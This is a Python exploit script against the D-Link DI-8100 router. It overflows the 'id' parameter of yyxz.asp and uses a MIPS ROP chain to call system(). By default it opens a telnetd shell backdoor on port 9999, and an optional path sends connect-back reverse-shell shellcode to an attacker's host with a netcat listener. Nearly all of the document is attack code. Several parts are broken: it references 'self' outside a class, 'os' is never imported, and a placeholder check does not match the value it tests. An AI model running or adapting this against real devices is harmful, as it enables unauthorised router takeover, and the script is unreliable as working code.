#!/usr/bin/env python3
"""
D-Link DI-8100 yyxz.asp sprintf Buffer Overflow - ROP to system() Exploit
Vulnerability: Stack buffer overflow in 'id' parameter of yyxz.asp
Architecture: MIPS-32 little-endian, NX disabled, No PIE
Author: Integrated from previous ROP analysis
Usage: python3 exploit.py --target 192.168.0.1 --lhost <your_ip> --lport <port>
"""

import requests
import time
import argparse
import sys
import socket
import threading
from pwn import *

# ----------------- Configuration -----------------
TARGET = "192.168.0.1"
USERNAME = "admin"
PASSWORD = "admin"
VULN_PATH = "/yyxz.asp"
VULN_PARAM = "id"

# ROP Gadgets and addresses (fixed due to no PIE)
SYSTEM_ADDR = 0x00483FE0          # address of _system stub (PLT)
GADGET_A0_SP = 0x0040e7e4         # addiu $a0, $sp, 0x18; lw $v0,0x18($sp); lw $gp,0x10($sp); lw $ra,0x20($sp); jr $ra; addiu $sp,$sp,0x28
GP_VALUE = 0x5d6e30             # FIXME: replace with actual .got or safe $gp value (see notes below)

# Offset to return address (needs to be determined)
CRASH_OFFSET = 260                # FIXME: adjust based on crash test (use --find-offset)

# Command to execute (default: reverse shell via telnetd)
CMD = b"telnetd -l /bin/sh -p 9999\x00"

# ----------------- Helper Functions -----------------

def login(session,target, username="admin", password="admin"):
    """Login to the router"""
    print("[*] Logging in...")
    login_url = f"http://{self.target}/login.cgi"
    data = {
        "user": username,
        "password": password
    }
    try:
        response = self.session.post(login_url, data=data, timeout=10)
        # 检查是否成功：响应200且cookie中有登录标识（如果有）
        if response.status_code == 200:
            print("[+] Login request successful")
            # 打印调试信息（可选）
            print(f"[DEBUG] Cookies: {self.session.cookies.get_dict()}")
            return True
        else:
            print("[-] Login failed")
            return False
    except Exception as e:
        print(f"[-] Login error: {e}")
        return False

def test_crash(session, target, length):
    """Send payload of given length and detect crash (connection drop)."""
    url = f"http://{target}{VULN_PATH}"
    payload = "A" * length
    data = {VULN_PARAM: payload}
    try:
        r = session.post(url, data=data, timeout=5)
        return False  # no crash
    except requests.exceptions.ConnectionError:
        return True   # crash (connection refused/reset)
    except Exception:
        return True

def find_offset(session, target):
    """Binary search to find minimal crash offset."""
    print("[*] Finding crash offset...")
    low, high = 50, 500
    crash_offset = None
    while low <= high:
        mid = (low + high) // 2
        print(f"    Testing length {mid}...", end=" ")
        sys.stdout.flush()
        if test_crash(session, target, mid):
            crash_offset = mid
            high = mid - 1
            print("CRASH")
        else:
            low = mid + 1
            print("OK")
    if crash_offset:
        print(f"[+] Minimal crash offset: {crash_offset}")
        return crash_offset
    else:
        print("[-] Could not determine offset.")
        return None

# ----------------- Exploit Generation -----------------

def build_rop_payload(offset, cmd_str):
    """
    Construct ROP chain using gadget 0x0040e7e4 to set $a0 and call system().
    Stack layout after overflow:
        [padding A*offset]
        [gadget_addr]        # $ra for vuln function
        [0x41414141] * 3     # padding
        [gp_value]           # lw $gp, 0x10($sp)
        [0x41414141]         # padding
        [cmd_str[0:4]]       # placed at $sp+0x18 -> $a0 points here
        [cmd_str[4:8]]       # rest of command (padded with \x00)
        [system_addr]        # lw $ra, 0x20($sp) -> jump to system
    """
    # Ensure cmd is multiple of 4 and null-terminated
    if len(cmd_str) % 4 != 0:
        cmd_str += b"\x00" * (4 - (len(cmd_str) % 4))
    else:
        cmd_str += b"\x00" * 4  # extra null termination

    # Split command into 4-byte chunks
    chunks = [cmd_str[i:i+4] for i in range(0, len(cmd_str), 4)]
    if len(chunks) < 2:
        chunks.append(b"\x00"*4)

    # Build payload
    payload = b"A" * offset
    payload += p32(GADGET_A0_SP)          # gadget address
    payload += p32(0x41414141)            # padding (lw $v0,0x18 doesn't matter)
    payload += p32(0x41414141)
    payload += p32(0x41414141)
    payload += p32(GP_VALUE)              # $gp (needed for later? we don't care)
    payload += p32(0x41414141)            # padding
    payload += chunks[0]                  # $a0 points here (offset 0x18)
    payload += chunks[1]                  # rest of command
    payload += p32(SYSTEM_ADDR)           # $ra -> system()
    return payload

def build_jr_sp_payload(offset, shellcode):
    """Alternative: jr $sp + shellcode (requires jr $sp gadget)."""
    JR_SP_GADGET = 0x0  # FIXME: find with ropper
    payload = b"A" * offset
    payload += p32(JR_SP_GADGET)
    payload += b"\x00" * 20     # nop sled (optional)
    payload += shellcode
    return payload

# ----------------- Network Helpers -----------------

def start_listener(lport):
    """Start a netcat listener in a separate thread."""
    def listen():
        os.system(f"nc -lvp {lport}")
    t = threading.Thread(target=listen)
    t.daemon = True
    t.start()

def reverse_shell_listener(lport):
    """Alternative: simple socket server to catch reverse shell."""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", lport))
    s.listen(1)
    print(f"[*] Listening on port {lport} for reverse shell...")
    conn, addr = s.accept()
    print(f"[+] Connection from {addr}")
    # Interactive shell
    import pty
    pty.spawn("/bin/bash")
    # Or use simple loop:
    # while True:
    #     data = conn.recv(1024)
    #     if not data: break
    #     sys.stdout.buffer.write(data)
    #     sys.stdout.flush()
    #     cmd = input()
    #     conn.send(cmd.encode() + b"\n")
    conn.close()

# ----------------- Main -----------------

def main():
    parser = argparse.ArgumentParser(description="DI-8100 yyxz.asp ROP Exploit")
    parser.add_argument("--target", default=TARGET, help="Router IP address")
    parser.add_argument("--lhost", help="Your IP for reverse shell (if using reverse payload)")
    parser.add_argument("--lport", type=int, default=4444, help="Listener port")
    parser.add_argument("--find-offset", action="store_true", help="Auto-detect crash offset")
    parser.add_argument("--offset", type=int, default=CRASH_OFFSET, help="Manually specify offset")
    parser.add_argument("--cmd", default=None, help="Custom command to execute (default: telnetd backdoor)")
    parser.add_argument("--payload-type", choices=["system", "jrsp"], default="system", help="ROP payload type")
    args = parser.parse_args()

    global GP_VALUE
    # Attempt to guess GP_VALUE if not set
    if GP_VALUE == 0x5dee20 :
        print("[!] GP_VALUE not set. Using placeholder 0x00438xxx. This may cause crash.")
        print("[!] To find correct $gp, run: readelf -S jhttpd | grep .got")
        # As fallback, try common value
        GP_VALUE = 0x00438d60  # typical .got start for this binary

    session = requests.Session()
    if not login(session, args.target, USERNAME, PASSWORD):
        return 1

    offset = args.offset
    if args.find_offset:
        offset = find_offset(session, args.target)
        if not offset:
            print("[-] Exiting.")
            return 1

    print(f"[*] Using offset: {offset}")

    # Prepare command string
    if args.cmd:
        cmd = args.cmd.encode() + b"\x00"
    else:
        # Default: start telnetd on port 9999
        cmd = b"telnetd -l /bin/sh -p 9999\x00"
        print("[*] Default command: telnetd -l /bin/sh -p 9999")
        print("[*] After exploit, connect with: telnet {} 9999".format(args.target))

    # Build payload
    if args.payload_type == "system":
        payload = build_rop_payload(offset, cmd)
    else:
        # Need jr $sp gadget - generate shellcode for reverse shell
        if not args.lhost:
            print("[-] --lhost required for reverse shell payload")
            return 1
        context.arch = 'mips'
        context.endian = 'little'
        shellcode = asm(shellcraft.mips.linux.connect(args.lhost, args.lport))
        shellcode += asm(shellcraft.mips.linux.dupsh())
        payload = build_jr_sp_payload(offset, shellcode)
        start_listener(args.lport)

    print(f"[*] Sending payload ({len(payload)} bytes)...")
    url = f"http://{args.target}{VULN_PATH}"
    data = {VULN_PARAM: payload}

    try:
        r = session.post(url, data=data, timeout=5)
        print("[+] Request sent, response code:", r.status_code)
        print("[!] If exploit succeeded, the device may have crashed or executed command.")
    except requests.exceptions.ConnectionError:
        print("[+] Connection lost - likely exploited successfully (device crashed or command executed).")
        if args.payload_type == "system" and b"telnetd" in cmd:
            print("[*] Try connecting: telnet {} 9999".format(args.target))
    except Exception as e:
        print(f"[-] Error: {e}")

if __name__ == "__main__":
    sys.exit(main())
